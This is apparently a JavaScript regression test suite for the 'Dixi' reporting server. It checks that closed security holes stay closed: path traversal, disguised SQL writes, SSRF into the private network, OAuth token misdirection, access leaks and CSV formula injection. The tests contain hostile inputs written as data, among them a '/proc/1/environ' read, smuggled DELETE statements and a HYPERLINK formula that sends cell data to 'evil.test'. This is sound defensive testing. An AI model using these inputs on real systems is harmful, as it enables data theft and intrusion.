// The holes closed on 28.12.2026, each tried the way somebody would use it (docs/BAO-MAT.md). A real Dixi, people of every role.
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const { spawn, spawnSync } = require('node:child_process');
const crypto = require('node:crypto');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');
const { freePort } = require('./lib/port.js');

const APP = path.join(__dirname, '..'), SECRET = 'test-proxy-secret-hard-' + process.pid;
const ADMIN = 'admin@example.com', EDITOR = 'editor@example.com', NORTH = 'north@example.com', VIEWER = 'viewer@example.com', GUEST = 'guest';
let PORT = 0, child = null, work = '', logs = '';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function call(pathname, { as = ADMIN, method = 'GET', body, raw, headers: more, port = PORT } = {}) {
  const headers = Object.assign(as ? { 'x-dixi-proxy-secret': SECRET, 'x-remote-user': as } : {}, body !== undefined ? { 'content-type': 'application/json' } : {}, more);
  const r = await fetch(`http://127.0.0.1:${port}${pathname}`, { method, headers, body: raw || (body === undefined ? undefined : JSON.stringify(body)), redirect: 'manual', signal: AbortSignal.timeout(60000) });
  const text = await r.text(); let json = null; try { json = JSON.parse(text); } catch (e) { /* not JSON */ }
  return { status: r.status, text, json };
}
const post = (p, body, as) => call(p, { method: 'POST', body, as });
async function start(env) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dixi-hardening-')), port = await freePort();
  const c = spawn(process.execPath, ['-r', './dixi-auth.js', 'server.js'], { cwd: APP, stdio: ['ignore', 'pipe', 'pipe'],
    env: Object.assign({}, process.env, { PORT: String(port), DIXI_BIND: '127.0.0.1', WORK_DIR: dir, DATA_DIR: path.join(dir, '_data'), DIXI_PROXY_SECRET: SECRET, ADMIN_EMAILS: ADMIN, DIXI_GUEST_USER: GUEST,
      DIXI_SECRET_KEY: 'k'.repeat(44), DIXI_LICENSE: '', NODE_ENV: 'test', REBUILD_AT: '23:59', DIXI_EMAIL_DOMAINS: 'example.com', DIXI_EDITOR_PACKAGES: '', DIXI_AUTH: '' }, env) });
  c.stdout.on('data', (b) => { logs += b; }); c.stderr.on('data', (b) => { logs += b; });
  for (let i = 0; i < 300; i++) { try { if ((await fetch(`http://127.0.0.1:${port}/healthz`)).ok) return { c, dir, port }; } catch (e) { if (c.exitCode !== null) break; } await sleep(100); }
  throw new Error('did not start\n' + logs.slice(-3000));
}
const PAGE = '<!doctype html><html><head><title>t</title></head><body><span data-dixi="period"></span><script>async function ingestInlineGz(list) { document.title = String(list.length); }</script></body></html>';
const S = (name) => ({ name, type: 'STRING' });
const SQL = 'SELECT region, mark FROM sales', RLS = { dimension: 'region', datasets: { sales: 'region' }, public: [] };
const specOf = (rls, q) => JSON.stringify(Object.assign({ title: 'Sales', builder: 'builder/report.html', period: { window: 'state' }, queries: [Object.assign({ label: 'sales', connection: 'dixi', file: 'queries/sales.sql' }, q)] }, rls ? { rls } : {}));
const pkg = (rls, sql = SQL, q) => ({ note: 'a package for the tests', title: 'Sales', files: [{ path: 'spec.json', content: specOf(rls, q) }, { path: 'queries/sales.sql', content: sql }, { path: 'builder/report.html', content: PAGE }] });
const paste = (id, rls, sql, as, q, page = PAGE) => post('/_ai/paste', { report: id, note: 'a change for the tests of today', text: `===== FILE: spec.json =====\n${specOf(rls, q)}\n===== FILE: queries/sales.sql =====\n${sql}\n===== FILE: builder/report.html =====\n${page}\n===== END =====` }, as);
async function send(id, p) {
  const raw = Buffer.from(JSON.stringify(p)), gz = zlib.gzipSync(raw);
  return call(`/_upload_pkg?id=${id}&seq=1&total=1&sha256=${crypto.createHash('sha256').update(raw).digest('hex')}`, { method: 'POST', raw: gz });
}
async function drafted(id) {
  let ph = ''; for (let i = 0; i < 300 && !['san-sang', 'loi'].includes(ph); i++) { await sleep(100); ph = ((await call('/_status')).json[id + '-preview'] || {}).phase || ''; }
  assert.equal(ph, 'san-sang', logs.slice(-2500));
}
const rowOf = async (id, as) => ((await call('/_cockpit', { as })).json.reports || []).find((x) => x.id === id) || null;
const share = async (id, ds, as) => { const r = await rowOf(id); return post('/_grants', { id, v: r.quyenV, xacNhanToi: true, ds: [{ kieu: 'nguoi', id: ADMIN, vai: 'chu', den: '' }].concat(ds) }, as); };
const person = (id, vai) => ({ kieu: 'nguoi', id, vai, den: '' });
const marks = async (as, id) => {
  const r = await call(`/r/${id}?frame=1`, { as }); if (r.status !== 200) return r.status;
  const all = [...r.text.matchAll(/H4sI[A-Za-z0-9+/=]+/g)].map((m) => { try { return zlib.gunzipSync(Buffer.from(m[0], 'base64')).toString(); } catch (e) { return ''; } }).join(' ');
  return ['n-mark', 's-mark'].filter((w) => all.includes(w));
};

test.before(async () => {
  ({ c: child, dir: work, port: PORT } = await start({}));
  assert.equal((await post('/_datasets/save', { isNew: true, code: 'sales', name: 'sales', mode: 'replace', columns: [S('region'), S('mark')] })).status, 200);
  const c = await post('/_datasets/check', { code: 'sales', fileName: 's.csv', b64: Buffer.from('region,mark\nNorth,n-mark\nSouth,s-mark\n').toString('base64') });
  assert.equal((await post('/_datasets/commit', { token: c.json.token })).status, 200);
  for (const [id, rls] of [['scoped', RLS], ['open', null]]) {
    const r = await send(id, pkg(rls)); assert.equal(r.status, 200, r.text); await drafted(id);
    const p = await post('/_pkg_activate', { id, periodOk: true }); assert.equal(p.status, 200, p.text);
    for (let i = 0; i < 200 && !(await rowOf(id) || {}).ready; i++) await sleep(100);
  }
  assert.equal((await share('scoped', [person(EDITOR, 'sua'), person(NORTH, 'xem')])).status, 200);
  assert.equal((await share('open', [person(EDITOR, 'sua'), { kieu: 'all', id: '', vai: 'xem', den: '' }])).status, 200);
  const r = await post('/_rls', { id: 'scoped', rules: [EDITOR, NORTH].map((id) => ({ kieu: 'nguoi', id, values: ['North'] })) }); assert.equal(r.status, 200, r.text);
});
test.after(() => { if (child) child.kill(); try { fs.rmSync(work, { recursive: true, force: true }); } catch (e) { /* ignore */ } });

test('a query entry cannot name a file of the server, or bring its own SQL', async () => {
  const Q = require('../reports/queryspec.js'), dir = path.resolve('/pkg');
  for (const bad of [{ sqlFile: '/proc/1/environ' }, { sql: 'DELETE FROM t' }]) {
    const [k] = Object.keys(bad);
    const up = await send('open', pkg(null, SQL, bad)); assert.notEqual(up.status, 200); assert.match(up.text, new RegExp(`may not contain \\\\"${k}\\\\"`));
    const ai = await paste('open', null, SQL, ADMIN, bad); assert.equal(ai.status, 422, ai.text); assert.match(ai.text, /may not contain/);
    // A package stored before the check: it does not run either.
    assert.throws(() => Q.forChild({ label: 'x', connection: 'pg', range: 'a', ...bad }, dir), /may not contain/);
  }
  assert.throws(() => Q.forChild({ label: 'x', connection: 'pg', file: '../../_data/connections.json' }, dir), /queries/);
  assert.throws(() => Q.forChild({ label: 'x', connection: 'pg', file: 'queries/../../x.sql' }, dir), /queries/);
  assert.deepEqual(JSON.parse(Q.forChild({ label: 'x', connection: 'pg', file: 'queries/a.sql', time: 'day', odd: 1 }, dir)), { label: 'x', file: 'queries/a.sql', connection: 'pg', time: 'day', sqlFile: path.join(dir, 'queries', 'a.sql') });
});

test('SQL that writes stays a write, however it is dressed', async () => {
  const X = require('../query/sqltext.js'), W = /^(insert|update|delete|merge|drop|alter|create|truncate|exec|execute|call|commit|into)$/i;
  const bad = [['sqlserver', "SELECT 1 AS x /* /* */ ' */ DELETE FROM dbo.t COMMIT --'"], ['databricks', "WITH c AS (SELECT '\\'' AS a) DELETE FROM main.s.t WHERE 'a' <> 'b'"],
    ['oracle', "SELECT q'[']' AS a FROM dual; DELETE FROM t --'"], ['oracle', "SELECT q'[']' AS a, (DELETE FROM t) FROM dual --'"], ['databricks', 'DELETE FROM main.s.t'], ['postgres', "SELECT 'open"]];
  for (const [t, sql] of bad) assert.ok(X.onlyReads(sql, t, W), `${t}: ${sql}`);
  assert.ok(X.guard("WITH FUNCTION f RETURN NUMBER IS PRAGMA AUTONOMOUS_TRANSACTION; BEGIN NULL; END; SELECT f() FROM dual", 'oracle', W));
  for (const [t, sql] of [['oracle', "SELECT q'[it's a delete]' AS a, nq'{x'y}' AS b FROM dual"], ['sqlserver', "SELECT [delete], 'drop' AS b /* update */ FROM t;"], ['databricks', "-- all\nWITH a AS (SELECT 1 AS x) SELECT * FROM a"]]) assert.equal(X.onlyReads(sql, t, W), null, sql);
  const t0 = Date.now(), slow = await paste('open', null, '/* '.repeat(200000), ADMIN); assert.equal(slow.status, 422); assert.ok(Date.now() - t0 < 5000, 'one long comment held up the server');
});

test('an editor who may not use the connection changes the page, not what is asked', async () => {
  const wide = await paste('open', null, 'SELECT * FROM _dixi_uploads', EDITOR); assert.equal(wide.status, 422, wide.text); assert.match(wide.json.error, /not shared with you/);
  const page = await paste('open', null, SQL + '\r\n', EDITOR, undefined, PAGE.replace('<title>t', '<title>new')); assert.equal(page.status, 200, page.text); await drafted('open');
});

test('a draft of a public report is not for people without an account', async () => {
  assert.equal((await call('/r/open', { as: GUEST })).status, 200);
  assert.equal((await call('/r/open-preview', { as: GUEST })).status, 403); assert.equal((await call('/_live/open-preview', { as: GUEST })).status, 403);
  assert.equal((await call('/_status', { as: GUEST })).json['open-preview'], undefined); assert.equal(await rowOf('open-preview', GUEST), null);
  assert.equal((await call('/r/open-preview', { as: VIEWER })).status, 200);
});

test('row limits: a draft by somebody who is limited is opened only by people who see every row', async () => {
  assert.deepEqual([await marks(NORTH, 'scoped'), await marks(EDITOR, 'scoped')], [['n-mark'], ['n-mark']]);
  // The page of the draft may be theirs; its rows are not shown to them or to others who are limited, because the draft decides what «region» means.
  assert.equal((await paste('scoped', RLS, SQL, EDITOR, undefined, PAGE.replace('<title>t', '<title>x'))).status, 200); await drafted('scoped');
  assert.deepEqual([await marks(NORTH, 'scoped-preview'), await marks(EDITOR, 'scoped-preview'), await marks(ADMIN, 'scoped-preview')], [403, 403, ['n-mark', 's-mark']]);
  // The draft of an admin is shown within their rows, as before.
  assert.equal((await send('scoped', pkg(RLS, SQL + ' '))).status, 200); await sleep(300); await drafted('scoped');
  assert.deepEqual(await marks(NORTH, 'scoped-preview'), ['n-mark']);
});

test('viewers and guests do not read who works on a report', async () => {
  for (const as of [VIEWER, GUEST]) {
    const t = (await call('/_cockpit', { as })).json; const r = JSON.stringify([t.reports, t.bos]);
    assert.ok(t.reports.length); assert.ok(!/(admin|editor)@example\.com/.test(r), `${as}: ${(/.{60}(admin|editor)@example\.com/.exec(r) || [])[0]}`);
    assert.ok(!/(admin|editor)@example\.com/.test((await call('/_status', { as })).text));
  }
});

test('access: nobody outside the allowed domains, also when the page is not asked', async () => {
  const r = await share('open', [person('x@elsewhere.test', 'xem')]); assert.equal(r.status, 422, r.text); assert.match(r.json.error, /example\.com/);
  const m = await post('/_email/job', { report: 'open', to: [{ kieu: 'nguoi', id: 'x@elsewhere.test' }], content: 'xlsx', repeat: 'refresh' }, EDITOR); assert.equal(m.status, 400); assert.match(m.json.error, /outside the email domains/);
});

test('an AI connection ends with the person', async () => {
  const t = await post('/_mcp_tokens', { name: 'Claude', scope: 'read', days: 30 }, VIEWER); assert.equal(t.status, 200, t.text);
  const raw = (/dixi_[A-Za-z0-9_-]+/.exec(t.text) || [])[0]; assert.ok(raw, t.text);
  const ask = () => call('/mcp', { as: '', method: 'POST', body: { jsonrpc: '2.0', id: 1, method: 'tools/list' }, headers: { authorization: 'Bearer ' + raw } });
  assert.equal((await ask()).status, 200);
  const r = await post('/_people_revoke', { email: VIEWER }); assert.equal(r.status, 200, r.text); assert.equal(r.json.ai, 1); assert.match(r.json.message, /1 AI connection closed/);
  assert.equal((await ask()).status, 401);
});

test('anonymous registrations do not push out an app that is connected', async () => {
  const O = require('../access/oauth.js'), dir = fs.mkdtempSync(path.join(os.tmpdir(), 'dixi-oauth-'));
  O.init({ DATA: dir, isGuest: () => false, mcp: { origin: () => 'https://d.example', book: { read: () => [{ clientId: 'real', revoked: 0, expires: Date.now() + 1e6 }], audit() {}, save() {} } } });
  const file = path.join(dir, 'oauth-clients.json');
  fs.writeFileSync(file, JSON.stringify({ items: [{ client_id: 'real', client_name: 'Claude', redirect_uris: [], created: 1, lastUsed: 2 }].concat(Array.from({ length: 499 }, (_, i) => ({ client_id: 'x' + i, redirect_uris: [], created: 1000 + i, lastUsed: 0 }))) }));
  const srv = http.createServer((q, r) => O.handlePublic(q, r, new URL(q.url, 'http://x'))); await new Promise((ok) => srv.listen(0, '127.0.0.1', ok));
  const r = await fetch(`http://127.0.0.1:${srv.address().port}/oauth/register`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ client_name: 'n', redirect_uris: ['http://localhost:1/cb'], token_endpoint_auth_method: 'none' }) });
  assert.equal(r.status, 201, await r.text()); srv.close();
  const ids = JSON.parse(fs.readFileSync(file, 'utf8')).items.map((x) => x.client_id); assert.ok(ids.includes('real')); assert.ok(!ids.includes('x0')); assert.ok(ids.length <= 452);
});

test('addresses of the own network, in every writing', () => {
  const N = require('../lib/private-net.js');
  for (const ip of ['127.0.0.1', '10.1.2.3', '169.254.169.254', '172.17.0.1', '192.168.1.1', '100.64.0.1', '0.0.0.0', '::1', '::', '::ffff:127.0.0.1', '::ffff:7f00:1', '::ffff:a9fe:a9fe', 'fd00::1', 'fe80::1%eth0', '64:ff9b::7f00:1', '', 'x']) assert.equal(N.isPrivate(ip), true, ip);
  for (const ip of ['8.8.8.8', '172.32.0.1', '2606:4700:4700::1111', '::ffff:8.8.8.8']) assert.equal(N.isPrivate(ip), false, ip);
  assert.deepEqual(['db.example.com:5432', 'https://db.example.com/x', '::1', '[::1]:8123', 'https://[::ffff:127.0.0.1]/', 'example.com:x@127.0.0.1', 'user@127.0.0.1', '', 'a b', '[x'].map(N.hostIn),
    ['db.example.com', 'db.example.com', '::1', '::1', '::ffff:127.0.0.1', '', '', '', '', '']);
});

test('a connection of somebody who is not an admin reaches nothing inside: not by name, by redirect or by a driver', async () => {
  let hits = 0; const inside = http.createServer((q, r) => { hits++; r.end('[]'); }); await new Promise((ok) => inside.listen(0, '127.0.0.1', ok));
  const port = inside.address().port;
  const code = `const net=require('node:net'),dns=require('node:dns');const out=[];const real=dns.lookup;dns.lookup=(n,o,cb)=>n==='evil.test'?(typeof o==='function'?o:cb)(null,o&&o.all?[{address:'127.0.0.1',family:4}]:'127.0.0.1',4):real(n,o,cb);
    const sock=(...a)=>new Promise(r=>{const s=net.connect(...a);s.on('connect',()=>r('IN'));s.on('error',e=>r(e.code||e.message))});
    const web=(u)=>fetch(u).then(()=>'IN',e=>(e.cause&&(e.cause.code||(e.cause.errors||[{}])[0].code))||e.message);
    (async()=>{out.push(await sock(${port},'127.0.0.1'),await sock({host:'localhost',port:${port}}),await sock({host:'evil.test',port:${port}}),await sock({host:'::ffff:127.0.0.1',port:${port}}),await web('http://127.0.0.1:${port}/'),await web('http://evil.test:${port}/'),await web('http://localhost:${port}/'));
    try{const pg=require('pg');const c=new pg.Client({host:'evil.test',port:${port},user:'a',database:'b',connectionTimeoutMillis:3000});await c.connect();out.push('IN')}catch(e){out.push(e.code||e.message)}
    console.log(JSON.stringify(out));process.exit(0)})()`;
  const url = require('node:url').pathToFileURL(path.join(APP, 'preload.mjs')).href;
  const run = (env) => new Promise((ok) => { let o = ''; const c = spawn(process.execPath, ['--import', url, '-e', code], { cwd: APP, env: Object.assign({}, process.env, { HTTPS_PROXY: '', https_proxy: '' }, env) }); c.stdout.on('data', (d) => { o += d; }); c.stderr.on('data', (d) => { o += d; }); c.on('close', () => ok(o)); });
  const no = await run({ DIXI_BLOCK_PRIVATE: '1' }); assert.deepEqual(JSON.parse(no.trim().split('\n').find((l) => l.startsWith('["'))), Array(8).fill('EDIXIPRIVATE'), no); assert.equal(hits, 0);
  const yes = await run({ DIXI_BLOCK_PRIVATE: '' }); assert.ok(JSON.parse(yes.trim().split('\n').find((l) => l.startsWith('["'))).slice(0, 7).every((x) => x === 'IN'), yes); inside.close();
});

test('signing in with Databricks sends the secret of this Dixi to Databricks only', () => {
  const r = spawnSync(process.execPath, ['-e', `const O=require('./datasources/connect-oauth.js');const u=(h)=>O.provider('databricks',{host:h}).tokenUrl;console.log(JSON.stringify([u('adb-1.2.azuredatabricks.net'),u('https://dbc-1.cloud.databricks.com/'),u('attacker.example'),u('x.azuredatabricks.net.attacker.example'),u('attacker.example/.azuredatabricks.net'),u('data.corp.example')]))`],
    { cwd: APP, encoding: 'utf8', env: Object.assign({}, process.env, { DIXI_DBX_OAUTH_CLIENT_ID: 'c', DIXI_DBX_OAUTH_CLIENT_SECRET: 's', DIXI_DBX_OAUTH_HOSTS: 'data.corp.example' }) });
  assert.deepEqual(JSON.parse(r.stdout), ['https://adb-1.2.azuredatabricks.net/oidc/v1/token', 'https://dbc-1.cloud.databricks.com/oidc/v1/token', '', '', '', 'https://data.corp.example/oidc/v1/token'], r.stderr);
});

test('an address nobody can read gets an answer', async () => {
  for (const p of ['/f/%FF', '/f/x', '//']) assert.ok([400, 404, 401, 200].includes((await call(p, { as: '' })).status), p);
  assert.equal((await call('/healthz')).status, 200);
});

test('a table that people outside fill in opens in Excel as text', async () => {
  assert.equal((await post('/_datasets/save', { isNew: true, code: 'asks', name: 'asks', mode: 'append', columns: [S('a'), S('b')] })).status, 200);
  const c = await post('/_datasets/check', { code: 'asks', fileName: 's.csv', b64: Buffer.from('a,b\n"=HYPERLINK(""https://evil.test/?""&A2,""Open"")",+84 90 123\n@SUM(1),-12.5\n').toString('base64') }); assert.ok(c.json.token, c.text);
  await post('/_datasets/commit', { token: c.json.token });
  const t = (await call('/_datasets/export?code=asks')).text; assert.match(t, /"'=HYPERLINK/); assert.match(t, /'@SUM/); assert.match(t, /,\+84 90 123/); assert.match(t, /,-12\.5/);
});

test('without a key no password is stored', async () => {
  const x = await start({ DIXI_SECRET_KEY: '' });
  try {
    const r = await call('/_connections', { method: 'POST', port: x.port, body: { isNew: true, id: 'pg', name: 'pg', type: 'postgres', config: { host: 'db.example.com', database: 'd', user: 'u' }, secret: { password: 'p' }, dung: [] } });
    assert.notEqual(r.status, 200); assert.match(r.text, /DIXI_SECRET_KEY/);
    const f = path.join(x.dir, '_data', 'connections.json'); assert.ok(!fs.existsSync(f) || !/plain/.test(fs.readFileSync(f, 'utf8')));
  } finally { x.c.kill(); await sleep(200); try { fs.rmSync(x.dir, { recursive: true, force: true }); } catch (e) { /* ignore */ } }
});
